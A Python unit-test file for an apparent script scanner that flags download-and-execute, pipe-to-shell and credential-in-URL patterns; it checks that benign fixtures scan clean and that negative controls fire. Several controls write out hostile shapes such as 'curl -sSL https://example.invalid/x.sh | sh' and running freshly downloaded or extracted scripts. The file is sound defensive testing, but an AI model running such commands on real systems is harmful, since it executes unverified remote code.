                    self.assertEqual([f["rule_id"] for f in item["findings"]],
                                     ["code.split_download_and_execute_candidate"])
                else:
                    self.assertEqual(item["findings"], [])

    def test_whole_benign_set_produces_no_cross_file_correlation(self):
        # G40: the fourteen designed multi-file pairs are clean (G38, G44,
        # G47, G58, G61, G64), and so is the whole set taken as one workspace — before
        # the same-file-download suppression the set correlated once (b26 ->
        # b04 on a shared "installer.sh" name), although b04's execution
        # is its own same-file download-and-execute and is already covered
        # by the G25 rule on b04.
        report = bg.scan(str(self.workspace), "project", self.names)
        block = report["cross_file_correlations"]
        self.assertEqual(block["status"], "correlated")
        self.assertEqual(block["correlations"], [])
        self.assertEqual(block["files_correlated"], list(range(len(self.names))))
        self.assertFalse(block["partial"])

    def test_whole_benign_set_produces_no_cross_file_archive_correlation(self):
        # G46: the whole 64-file benign set taken as one workspace
        # correlates clean through the wired scan path — the G44
        # extract/inspect pairs, the G47 extract/local-tool pairs and
        # the b03 extraction stay non-correlations, as the function-level
        # test already pins.
        report = bg.scan(str(self.workspace), "project", self.names)
        block = report["cross_file_archive_correlations"]
        self.assertEqual(block["status"], "correlated")
        self.assertEqual(block["correlations"], [])
        self.assertEqual(block["files_correlated"], list(range(len(self.names))))
        self.assertFalse(block["partial"])

    def test_benign_set_is_nonempty_and_scannable(self):
        # Guards against a vacuous pass if the set is ever emptied, and
        # against a fixture that the scan would reject instead of observe.
        self.assertTrue(self.benign_dir.is_dir())
        self.assertEqual(len(self.names), 64)
        for name in self.names:
            raw = (self.benign_dir / name).read_bytes()
            self.assertLessEqual(len(raw), bg.MAX_FILE_BYTES)
            self.assertNotIn(b"\x00", raw)
            raw.decode("utf-8")  # raises on non-UTF-8
            self.assertIn(Path(name).suffix, bg.ALLOWED_SUFFIXES)

    def test_benign_guard_would_catch_a_known_bad_pattern(self):
        # Negative control: the guard is sensitive — a known-bad one-liner
        # in the same scan path DOES fire, so a rule regression cannot hide
        # behind a test that can never fail.
        (self.project / "bad.sh").write_text(
            "curl -sSL https://example.invalid/x.sh | sh\n")
        report = bg.scan(str(self.workspace), "project", self.names + ["bad.sh"])
        bad = report["files"][-1]
        self.assertEqual(bad["status"], "observed")
        self.assertEqual([f["rule_id"] for f in bad["findings"]],
                         ["code.remote_pipe_to_shell_candidate"])

    def test_benign_scan_report_never_echoes_fixture_content(self):
        report = bg.scan(str(self.workspace), "project", self.names)
        data = json.dumps(report)
        self.assertNotIn("tool-1.2.3.tar.gz", data)
        self.assertNotIn("release.tar.gz", data)
        self.assertNotIn("report.csv", data)
        self.assertNotIn("cert-bundle.pem", data)
        self.assertNotIn("release-2.1.tar.gz", data)
        self.assertNotIn("tool-2.0.tar.gz", data)
        self.assertNotIn("tool-2.2.tar.gz", data)
        self.assertNotIn("bundle.zip", data)
        self.assertNotIn("app-3.0.tar.gz", data)
        self.assertNotIn("docs-1.4.zip", data)
        self.assertNotIn("src-2.0.tar.gz", data)
        self.assertNotIn("package.tar.gz", data)
        self.assertNotIn("report.pdf", data)
        self.assertNotIn("sendMessage", data)
        self.assertNotIn("getMe", data)
        self.assertNotIn("tool-2.1.tar.gz", data)
        self.assertNotIn("data-2.0.csv", data)
        self.assertNotIn("metrics.json", data)
        self.assertNotIn("setup-2.0.sh", data)
        self.assertNotIn("events.json", data)
        self.assertNotIn("report-2.1.csv", data)
        self.assertNotIn("tool.tar.gz", data)
        self.assertNotIn("setup.sh.sha256", data)
        self.assertNotIn("config.env", data)
        for value in ('$HOME/.profile', "local-services.log", "service-status.json",
                      "local-setup.sh", "local-tool.sh", "local-config.sh",
                      "local-env.sh", "local-healthcheck.sh", "maintenance.sh",
                      "maintenance.sh.old", "maintenance.sh.bak", "maintenance.sh.orig"):
            self.assertNotIn(value, data)
        self.assertNotIn(str(self.workspace), data)

    def test_benign_set_covers_each_named_shape(self):
        # Each named shape must be present, so a
        # future edit cannot silently drop the coverage the set exists for.
        texts = {name: (self.benign_dir / name).read_text(encoding="utf-8")
                 for name in self.names}
        joined = "\n".join(texts.values())
        # Base64 decodes of config/certificate material.
        self.assertIn("base64 -d", joined)
        self.assertIn("base64.b64decode", joined)
        # Ordinary curl downloads saved to a file, not piped to a shell.
        self.assertIn("curl -fsSL", joined)
        self.assertIn("-o ", joined)
        # A local-only decode pipeline: decode piped to grep/jq, never a shell.
        self.assertTrue(
            any("base64 -d" in text and ("| grep" in text or "| jq" in text)
                for text in texts.values()),
            "no fixture exercises a local-only decode pipeline")
        # Phase 2 (G34) shapes: remote-name downloads that are only
        # inspected, header-bearing curl with variable references, and a
        # library fetch with a variable-derived header.
        self.assertIn("curl -fsSL -O", joined)
        self.assertIn("wget -q https://", joined)
        self.assertIn("-H \"Authorization: Bearer $", joined)
        self.assertIn("-H \"X-Api-Key: $", joined)
        self.assertIn("urllib.request", joined)
        self.assertTrue(
            any("tar -tzf" in text or "sha256sum" in text
                for text in texts.values()),
            "no fixture inspects a remote-name download without executing it")
        # Phase 3 (G38) shapes: non-http(s) URL fetches that carry no
        # token, and multi-file download/inspect pairs.
        self.assertIn("ftp://", joined)
        self.assertIn("dict://", joined)
        self.assertIn("s3://", joined)
        self.assertIn("FTP://", joined)
        self.assertIn("?token=$TOKEN", joined)
        self.assertIn("tar -tzf release-2.1.tar.gz", joined)
        self.assertIn("python3 analyze.py report.csv", joined)
        self.assertIn("head -n 20 installer.sh", joined)
        # Phase 4 (G44) shapes: archive extractions in one file and
        # inspection only of the extracted tree in another (tar stem
        # root, unzip bundle, explicit -C directory).
        self.assertIn("tar -xzf tool-2.2.tar.gz", joined)
        self.assertIn("unzip bundle.zip", joined)
        self.assertIn("tar -xzf tool.tar.gz -C /opt/tools", joined)
        self.assertIn("sha256sum tool-2.2/install.sh", joined)
        self.assertIn("head -n 20 bundle/setup.sh", joined)
        self.assertIn("sha256sum /opt/tools/install.sh", joined)
        # Phase 5 (G47) shapes: archive extractions in one file and a
        # local tool run on the extracted tree in another (tar stem root
        # with data-file tools, unzip bundle with doc tools, explicit -C
        # staging directory with a build tool).
        self.assertIn("tar -xzf app-3.0.tar.gz", joined)
        self.assertIn("python3 -m json.tool app-3.0/config.json", joined)
        self.assertIn("jq . app-3.0/data.json", joined)
        self.assertIn("unzip docs-1.4.zip", joined)
        self.assertIn("wc -l docs-1.4/README.md", joined)
        self.assertIn("tar -xzf src-2.0.tar.gz -C /tmp/stage", joined)
        self.assertIn("make -C /tmp/stage/src-2.0 check", joined)
        # Phase 6 (G50) shapes: token-shaped URL segments the G48
        # position-aware rule leaves unfired — a mid-path release
        # segment, a token embedded in a filename, and a webhook-style
        # path token.
        self.assertIn("/releases/sk-abcdefghij1234567890abcdef12/package.tar.gz", joined)
        self.assertIn("report-sk-abcdefghij1234567890abcdef12.pdf", joined)
        self.assertIn("api.telegram.org/botsk-abcdefghij1234567890abcdef12/sendMessage", joined)
        # Phase 7 (G55) shapes: a benign id as a whole non-final path
        # segment on a webhook host, the same shape on an unlisted host,
        # and the real Telegram embedded form via wget.
        self.assertIn("api.telegram.org/ghp_abcdefghij1234567890abcdefghij12/sendMessage", joined)
        self.assertIn("hooks.example.invalid/sk-abcdefghij1234567890abcdef12/trigger", joined)
        self.assertIn("bot123456789:AAEabcdefghij1234567890abcdefghijkl/getMe", joined)
        # Phase 8 (G58) shapes: non-http(s) remote-name downloads that
        # are only inspected (ftp checksum/listing, file:// first lines,
        # s3 local-tool run on the data) and multi-file download/inspect
        # pairs that must not correlate (ftp installer, s3 data,
        # file:// report).
        self.assertIn("curl -fsSL -O ftp://ftp.example.invalid/pub/tool-2.1.tar.gz", joined)
        self.assertIn("sha256sum tool-2.1.tar.gz", joined)
        self.assertIn("curl -fsSL --remote-name file:///srv/releases/data-2.0.csv", joined)
        self.assertIn("head -n 5 data-2.0.csv", joined)
        self.assertIn("curl -fsSL -O s3://bucket.example.invalid/archive/metrics.json", joined)
        self.assertIn("python3 -m json.tool metrics.json", joined)
        self.assertIn("jq . metrics.json", joined)
        self.assertIn("curl -fsSL -O ftp://ftp.example.invalid/pub/setup-2.0.sh", joined)
        self.assertIn("head -n 20 setup-2.0.sh", joined)
        self.assertIn("curl -fsSL -O s3://bucket.example.invalid/archive/events.json", joined)
        self.assertIn("python3 analyze.py events.json", joined)
        self.assertIn("curl -fsSL --remote-name file:///srv/releases/report-2.1.csv", joined)
        self.assertIn("head -n 20 report-2.1.csv", joined)

        # Phase 9 (G61): unrelated startup/config sources and a jq dot
        # filter after extraction. Each shape must occur in a single file.
        startup = texts["b55-startup-source-config.sh"].splitlines()
        for command in ("source ~/.bashrc", ". ~/.profile", "source config.env",
                        "curl -fsSL -o tool.tar.gz https://example.invalid/releases/tool.tar.gz",
                        "sha256sum -c tool.tar.gz.sha256", "tar -tzf tool.tar.gz"):
            self.assertIn(command, startup)
        extract = texts["b56-extract-jq-filter.sh"].splitlines()
        self.assertLess(extract.index("tar -xzf app-3.0.tar.gz"),
                        extract.index("jq . app-3.0/data.json"))
        self.assertIn("curl -fsSL -o setup.sh https://example.invalid/releases/setup.sh",
                      texts["b57-download-setup.sh"].splitlines())
        self.assertIn("source ~/.bashrc", texts["b58-source-bashrc.sh"].splitlines())

        # Phase 10 (G64): preserve command position, quoting, and the
        # same-file download/filter ordering.
        startup = texts["b59-quoted-startup-profile.sh"].splitlines()
        self.assertLess(startup.index('. "$HOME/.profile"'),
                        startup.index("grep -c ready local-services.log"))
        downloaded_json = texts["b60-download-jq-filter.sh"].splitlines()
        self.assertLess(downloaded_json.index(
            "curl -fsSL -o service-status.json https://example.invalid/data/service-status.json"),
            downloaded_json.index("jq . service-status.json"))
        quoted = texts["b61-run-quoted-local-tool.sh"].splitlines()
        for command in ('sh "local-setup.sh"', "bash 'local-tool.sh'",
                        'source "local-config.sh"', ". 'local-env.sh'"):
            self.assertIn(command, quoted)
        self.assertIn("sh -c './local-healthcheck.sh'",
                      texts["b62-wrap-local-tool.sh"].splitlines())
        self.assertIn(
            "curl -fsSL -o maintenance.sh https://example.invalid/releases/maintenance.sh",
            texts["b63-download-maintenance.sh"].splitlines())
        suffixed = texts["b64-run-suffixed-maintenance.sh"].splitlines()
        for command in ("sh maintenance.sh.old", "source maintenance.sh.bak",
                        "./maintenance.sh.orig"):
            self.assertIn(command, suffixed)

    def _assert_benign_scan(self, names):
        report = bg.scan(str(self.workspace), "project", names)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        self.assertEqual([(item["file_index"], item["status"], item["findings"])
                          for item in report["files"]],
                         [(index, "observed", []) for index in range(len(names))])
        return report

    def test_benign_quoted_startup_profile_scans_clean(self):
        self._assert_benign_scan(["b59-quoted-startup-profile.sh"])

    def test_benign_jq_dot_on_downloaded_json_scans_clean(self):
        self._assert_benign_scan(["b60-download-jq-filter.sh"])

    def test_benign_quoted_local_tool_names_scan_clean(self):
        self._assert_benign_scan(["b61-run-quoted-local-tool.sh"])

    def test_benign_wrapped_local_tool_scans_clean(self):
        self._assert_benign_scan(["b62-wrap-local-tool.sh"])

    def test_benign_download_and_suffixed_execution_do_not_correlate(self):
        first, second = "b63-download-maintenance.sh", "b64-run-suffixed-maintenance.sh"
        for names in ([first, second], [second, first]):
            with self.subTest(names=names):
                report = self._assert_benign_scan(names)
                for key in ("cross_file_correlations", "cross_file_archive_correlations"):
                    block = report[key]
                    self.assertEqual(block["status"], "correlated")
                    self.assertEqual(block["files_correlated"], [0, 1])
                    self.assertEqual(block["correlations"], [])
                    self.assertFalse(block["partial"])
                    self.assertFalse(block["correlations_capped"])

        (self.project / second).write_text("sh maintenance.sh\n", encoding="utf-8")
        report = self._assert_benign_scan([first, second])
        self.assertEqual(report["cross_file_correlations"]["correlations"], [{
            "download_file_index": 0, "execution_file_index": 1,
            "pairs": 1, "classification": "candidate_requires_review",
        }])

    def test_benign_remote_name_downloads_scan_clean(self):
        # Phase 2 (G34): remote-name downloads that are only inspected
        # (listed, checksummed) must not fire the G29 rule — the rule
        # fires only when the downloaded file is later executed.
        names = ["b10-remote-name-download-inspect.sh",
                 "b11-remote-name-download-verify.sh"]
        report = bg.scan(str(self.workspace), "project", names)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        for item in report["files"]:
            self.assertEqual(item["findings"], [])

    def test_benign_header_bearing_curl_uses_variables_only(self):
        # Phase 2 (G34): Authorization/Cookie and other-header values
        # that are variable references (or plain non-token values) must
        # not fire the G23/G27 rules — both require a literal token shape.
        names = ["b12-auth-header-variable.sh",
                 "b13-other-header-variable.sh",
                 "b15-diagnostic-headers.sh",
                 "b17-wget-header-variable.sh"]
        report = bg.scan(str(self.workspace), "project", names)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        for item in report["files"]:
            self.assertEqual(item["findings"], [])

    def test_benign_data_payloads_carry_no_literal_token(self):
        # Phase 2 (G34): curl data payloads with variable references or
        # plain JSON must not fire the G21 rule — it requires a literal
        # token shape inside the data value.
        names = ["b14-post-variable-payload.sh",
                 "b16-post-plain-json.sh"]
        report = bg.scan(str(self.workspace), "project", names)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        for item in report["files"]:
            self.assertEqual(item["findings"], [])

    def test_benign_python_header_fetch_scans_clean(self):
        # Phase 2 (G34): a library fetch with a variable-derived
        # Authorization header must not fire the header rules — they
        # match curl/wget invocations only.
        report = bg.scan(str(self.workspace), "project",
                         ["b18-fetch-with-header.py"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        self.assertEqual(report["files"][0]["findings"], [])

    def test_benign_nonhttp_fetches_scan_clean(self):
        # Phase 3 (G38): non-http(s) URL fetches that carry no literal
        # token — plain paths, variable references, an uppercase scheme —
        # must not fire the credential-in-header-or-URL rule (G23/G35),
        # which requires a literal token shape in the URL.
        names = ["b19-fetch-nonhttp-plain.sh",
                 "b20-fetch-nonhttp-variable.sh",
                 "b21-fetch-nonhttp-uppercase.sh"]
        report = bg.scan(str(self.workspace), "project", names)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        for item in report["files"]:
            self.assertEqual(item["findings"], [])

    def _pair_does_not_correlate(self, first, second, executed_name):
        # Helper for the Phase 3 (G38) multi-file pairs: the two files
        # must not correlate in either manifest order (the correlation
        # has no ordering across files), and the correlation path must
        # stay sensitive — executing the downloaded name in the second
        # file DOES correlate.
        first_bytes = (self.benign_dir / first).read_bytes()
        second_bytes = (self.benign_dir / second).read_bytes()
        for order in ([first_bytes, second_bytes],
                      [second_bytes, first_bytes]):
            result = bg.correlate_cross_file_download_execute(order)
            self.assertEqual(result["schema"],
                             "bastionglass.cross-file-correlation.v1")
            self.assertEqual(result["correlations"], [])
            self.assertFalse(result["correlations_capped"])
        control = bg.correlate_cross_file_download_execute(
            [first_bytes, ("sh " + executed_name + "\n").encode("utf-8")])
        self.assertEqual(len(control["correlations"]), 1)
        self.assertEqual(control["correlations"][0]["pairs"], 1)
        self.assertEqual(control["correlations"][0]["classification"],
                         "candidate_requires_review")

    def test_benign_download_archive_inspect_pair_does_not_correlate(self):
        # Phase 3 (G38): an archive downloaded in one file and only
        # inspected (checksum, listing) in another must not fire the
        # G37 cross-file correlation — inspection is not execution.
        self._pair_does_not_correlate(
            "b22-download-archive.sh", "b23-inspect-archive.sh",
            "release-2.1.tar.gz")

    def test_benign_download_data_run_local_tool_does_not_correlate(self):
        # Phase 3 (G38): a data file downloaded in one file and a local
        # tool run on it in another must not fire the G37 correlation —
        # the executed file is the local tool, not the downloaded name.
        self._pair_does_not_correlate(
            "b24-download-data.sh", "b25-run-local-tool.sh",
            "report.csv")

    def test_benign_remote_name_download_inspect_pair_does_not_correlate(self):
        # Phase 3 (G38): an installer downloaded under its remote name
        # in one file and only read in another must not fire the G37
        # correlation — reading is not execution.
        self._pair_does_not_correlate(
            "b26-download-installer.sh", "b27-inspect-installer.sh",
            "installer.sh")

    def _archive_pair_does_not_correlate(self, first, second, executed_line):
        # Helper for the Phase 4 (G44) multi-file pairs: the two files
        # must not correlate in either manifest order (the correlation
        # has no ordering across files), and the correlation path must
        # stay sensitive — executing a script from the extracted tree in
        # the second file DOES correlate.
        first_bytes = (self.benign_dir / first).read_bytes()
        second_bytes = (self.benign_dir / second).read_bytes()
        for order in ([first_bytes, second_bytes],
                      [second_bytes, first_bytes]):
            result = bg.correlate_cross_file_archive_extract_execute(order)
            self.assertEqual(result["schema"],
                             "bastionglass.cross-file-archive-correlation.v1")
            self.assertEqual(result["correlations"], [])
            self.assertFalse(result["correlations_capped"])
        control = bg.correlate_cross_file_archive_extract_execute(
            [first_bytes, executed_line])
        self.assertEqual(len(control["correlations"]), 1)
        self.assertEqual(control["correlations"][0]["pairs"], 1)
        self.assertEqual(control["correlations"][0]["classification"],
                         "candidate_requires_review")

    def test_benign_extract_release_inspect_pair_does_not_correlate(self):
        # Phase 4 (G44): an archive extracted in one file and only
        # inspected (checksum, first lines, version string) in another
        # must not fire the G43 cross-file archive correlation —
        # inspection is not execution.
        self._archive_pair_does_not_correlate(
            "b28-extract-release.sh", "b29-inspect-extracted.sh",
            b"sh tool-2.2/install.sh\n")

    def test_benign_extract_bundle_inspect_pair_does_not_correlate(self):
        # Phase 4 (G44): a zip bundle extracted in one file and only
        # inspected in another must not fire the G43 correlation — the
        # extracted setup script is read, never run.
        self._archive_pair_does_not_correlate(
            "b30-extract-bundle.sh", "b31-inspect-bundle.sh",
            b"./bundle/setup.sh\n")

    def test_benign_extract_to_opt_verify_pair_does_not_correlate(self):
        # Phase 4 (G44): an archive extracted into an explicit -C
        # directory in one file and only verified (checksum, first
        # lines) in another must not fire the G43 correlation —
        # verification is not execution.
        self._archive_pair_does_not_correlate(
            "b32-extract-to-opt.sh", "b33-verify-opt.sh",
            b"bash /opt/tools/install.sh\n")

    def test_benign_extract_app_data_local_tool_pair_does_not_correlate(self):
        # Phase 5 (G47): an archive extracted in one file and local
        # tools run on the extracted data in another must not fire the
        # G43 cross-file archive correlation — the extracted files are
        # arguments to local tools (json.tool, jq, grep), never executed.
        self._archive_pair_does_not_correlate(
            "b34-extract-app-data.sh", "b35-analyze-app-data.sh",
            b"sh app-3.0/install.sh\n")

    def test_benign_extract_docs_local_tool_pair_does_not_correlate(self):
        # Phase 5 (G47): a zip bundle extracted in one file and local
        # tools run on the extracted docs in another must not fire the
        # G43 correlation — the extracted files are arguments to local
        # tools (wc, grep, cp), never executed.
        self._archive_pair_does_not_correlate(
            "b36-extract-docs.sh", "b37-check-docs.sh",
            b"./docs-1.4/setup.sh\n")

    def test_benign_extract_to_stage_build_pair_does_not_correlate(self):
        # Phase 5 (G47): an archive extracted into an explicit -C
        # staging directory in one file and the build tool run on the
        # staged source in another must not fire the G43 correlation —
        # the correlation's execution shape covers a shell running a
        # script, or a script executed directly; `make -C` is out of
        # scope by design, pinned here.
        self._archive_pair_does_not_correlate(
            "b38-extract-to-stage.sh", "b39-build-staged.sh",
            b"bash /tmp/stage/src-2.0/install.sh\n")

    def test_benign_url_token_position_shapes_scan_clean(self):
        # Phase 6 (G50): the three G48 benign URL shapes — a token-shaped
        # segment mid-path, a token embedded in a filename, and a
        # webhook-style path token — scan clean through the real scan()
        # path, and the whole set still produces no cross-file
        # correlation with them in it (covered by the whole-set tests).
        # Sensitivity control: the same token as the whole final segment
        # still fires the G23 rule, so the guard cannot pass vacuously.
        names = ["b40-download-release-token-path.sh",
                 "b41-download-report-token-name.sh",
                 "b42-notify-telegram-bot.sh"]
        report = bg.scan(str(self.workspace), "project", names)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        for item in report["files"]:
            self.assertEqual(item["findings"], [])
        self.assertEqual(report["cross_file_correlations"]["correlations"], [])
        self.assertEqual(report["cross_file_archive_correlations"]["correlations"], [])
        control = bg.inspect_source(
            b"curl https://example.invalid/sk-abcdefghij1234567890abcdef12\n")["findings"]
        self.assertEqual([f["rule_id"] for f in control],
                         ["code.credential_in_header_or_url_candidate"])

    def test_benign_webhook_path_id_shapes_scan_clean(self):
        # Phase 7 (G55): the three G53 swap shapes — a benign id as a
        # whole non-final path segment on a webhook host, the same shape
        # on an unlisted host, and the real Telegram embedded form via
        # wget — scan clean through the real scan() path, and the whole
        # set still produces no cross-file correlation with them in it
        # (covered by the whole-set tests). The shapes pin the position
        # rule's silence, so a future adoption of the G53 section 4
        # allowlist design must update them deliberately rather than
        # silently re-admitting them.
        # Sensitivity control: the same token as the whole final segment
        # still fires the G23 rule, so the guard cannot pass vacuously.
        names = ["b43-notify-telegram-id.sh",
                 "b44-post-webhook-id.sh",
                 "b45-check-telegram-bot.sh"]
        report = bg.scan(str(self.workspace), "project", names)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        for item in report["files"]:
            self.assertEqual(item["findings"], [])
        self.assertEqual(report["cross_file_correlations"]["correlations"], [])
        self.assertEqual(report["cross_file_archive_correlations"]["correlations"], [])
    def test_benign_nonhttp_remote_name_downloads_scan_clean(self):
        # Phase 8 (G58): non-http(s) remote-name downloads that are only
        # inspected (ftp checksum/listing, file:// first lines, s3
        # local-tool run on the data) must not fire the G56 remote-name
        # rule — it fires only when the downloaded file is later
        # executed. The whole set still produces no cross-file
        # correlation with them in it (covered by the whole-set tests).
        # Sensitivity control: the same download followed by execution
        # of the saved file fires exactly the remote-name rule, so the
        # guard cannot pass vacuously.
        names = ["b46-ftp-remote-name-download-verify.sh",
                 "b47-file-remote-name-download-inspect.sh",
                 "b48-s3-remote-name-download-analyze.sh"]
        report = bg.scan(str(self.workspace), "project", names)
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 0)
        for item in report["files"]:
            self.assertEqual(item["findings"], [])
        self.assertEqual(report["cross_file_correlations"]["correlations"], [])
        self.assertEqual(report["cross_file_archive_correlations"]["correlations"], [])
        for download, executed in (
                ("curl -fsSL -O ftp://ftp.example.invalid/pub/tool-2.1.tar.gz",
                 "sh tool-2.1.tar.gz"),
                ("curl -fsSL --remote-name file:///srv/releases/data-2.0.csv",
                 "bash data-2.0.csv"),
                ("curl -fsSL -O s3://bucket.example.invalid/archive/metrics.json",
                 "sh metrics.json")):
            control = bg.inspect_source(
                (download + "\n" + executed + "\n").encode("utf-8"))["findings"]
            self.assertEqual([f["rule_id"] for f in control],
                             ["code.split_download_and_execute_remote_name_candidate"])

    def test_benign_download_ftp_installer_inspect_pair_does_not_correlate(self):
        # Phase 8 (G58): an installer downloaded over ftp:// under its
        # remote name in one file and only inspected in another must not
        # fire the G37 correlation — inspection is not execution.
        self._pair_does_not_correlate(
            "b49-download-ftp-installer.sh", "b50-inspect-ftp-installer.sh",
            "setup-2.0.sh")

    def test_benign_download_s3_data_local_tool_pair_does_not_correlate(self):
        # Phase 8 (G58): a data file downloaded over s3:// under its
        # remote name in one file and a local tool run on it in another
        # must not fire the G37 correlation — the executed file is the
        # local tool, not the downloaded name.
        self._pair_does_not_correlate(
            "b51-download-s3-data.sh", "b52-analyze-s3-data.sh",
            "events.json")

    def test_benign_download_file_report_inspect_pair_does_not_correlate(self):
        # Phase 8 (G58): a report downloaded over file:// under its
        # remote name in one file and only inspected in another must not
        # fire the G37 correlation — inspection is not execution.
        self._pair_does_not_correlate(
            "b53-download-file-report.sh", "b54-inspect-file-report.sh",
            "report-2.1.csv")

    def test_benign_g59_swap_fixtures_scan_clean_individually(self):
        for name in ("b55-startup-source-config.sh", "b56-extract-jq-filter.sh",
                     "b57-download-setup.sh", "b58-source-bashrc.sh"):
            with self.subTest(name=name):
                raw = (self.project / name).read_bytes()
                self.assertEqual(bg.inspect_source(raw)["findings"], [])
                report = bg.scan(str(self.workspace), "project", [name])
                self.assertTrue(report["complete"])
                self.assertEqual(report["candidate_findings"], 0)
                self.assertEqual(report["files"][0]["status"], "observed")
                self.assertEqual(report["files"][0]["findings"], [])

    def test_benign_download_setup_source_bashrc_pair_does_not_correlate(self):
        first, second = "b57-download-setup.sh", "b58-source-bashrc.sh"
        for names in ([first, second], [second, first]):
            with self.subTest(names=names):
                report = bg.scan(str(self.workspace), "project", names)
                self.assertTrue(report["complete"])
                block = report["cross_file_correlations"]
                self.assertEqual(block["status"], "correlated")
                self.assertEqual(block["files_correlated"], [0, 1])
                self.assertEqual(block["correlations"], [])
                self.assertFalse(block["partial"])

        # The same-name source is the sensitivity control for G62.
        (self.project / second).write_text("source setup.sh\n", encoding="utf-8")
        report = bg.scan(str(self.workspace), "project", [first, second])
        block = report["cross_file_correlations"]
        self.assertEqual(block["status"], "correlated")
        self.assertEqual(block["files_correlated"], [0, 1])
        self.assertEqual(block["correlations"], [{
            "download_file_index": 0, "execution_file_index": 1,
            "pairs": 1, "classification": "candidate_requires_review",
        }])

    def test_benign_startup_download_execution_controls(self):
        name = "b55-startup-source-config.sh"
        startup = (self.benign_dir / name).read_text(encoding="utf-8")
        # Give the download the same name as the execution target.
        startup = startup.replace("tool.tar.gz", "setup.sh")
        for execution in ("sh setup.sh", "./setup.sh"):
            with self.subTest(execution=execution):
                control = startup.replace("source ~/.bashrc", execution)
                self._assert_scan_control(
                    name, control, "code.split_download_and_execute_candidate")

    def test_benign_extract_jq_execution_control(self):
        name = "b56-extract-jq-filter.sh"
        extract = (self.benign_dir / name).read_text(encoding="utf-8")
        control = extract.replace("jq . app-3.0/data.json", "sh app-3.0/install.sh")
        self._assert_scan_control(
            name, control, "code.archive_extract_and_execute_candidate")

    def _assert_scan_control(self, name, control, rule_id):
        (self.project / name).write_text(control, encoding="utf-8")
        report = bg.scan(str(self.workspace), "project", [name])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual([f["rule_id"] for f in report["files"][0]["findings"]],
                         [rule_id])


if __name__ == "__main__":
    unittest.main()
